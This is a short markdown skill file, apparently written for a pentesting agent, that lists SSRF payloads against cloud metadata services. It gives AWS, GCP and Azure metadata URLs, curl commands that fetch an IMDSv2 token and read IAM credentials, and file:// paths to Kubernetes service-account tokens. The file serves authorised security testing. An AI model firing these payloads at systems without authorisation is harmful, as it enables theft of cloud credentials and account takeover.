---
name: cloud_metadata_ssrf
description: Server-Side Request Forgery against cloud metadata services (AWS, GCP, Azure, Kubernetes)
---

# Cloud Metadata SSRF Testing

When an endpoint fetches URLs or accepts external links (e.g. webhooks, image imports, PDF renderers), test for SSRF against cloud internal metadata endpoints.

## 1. AWS EC2 Metadata
- **IMDSv1** (Direct GET):
  ```
  http://169.254.169.254/latest/meta-data/
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
  ```
- **IMDSv2** (Requires Token Header):
  ```bash
  TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
  curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
  ```

## 2. Google Cloud Platform (GCP)
Requires custom header `Metadata-Flavor: Google`:
```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://169.254.169.254/computeMetadata/v1/
```

## 3. Azure Instance Metadata Service
Requires `Metadata: true` header:
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

## 4. Kubernetes In-Cluster Secrets
Test local file inclusion / SSRF to read mounted service tokens:
```
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```
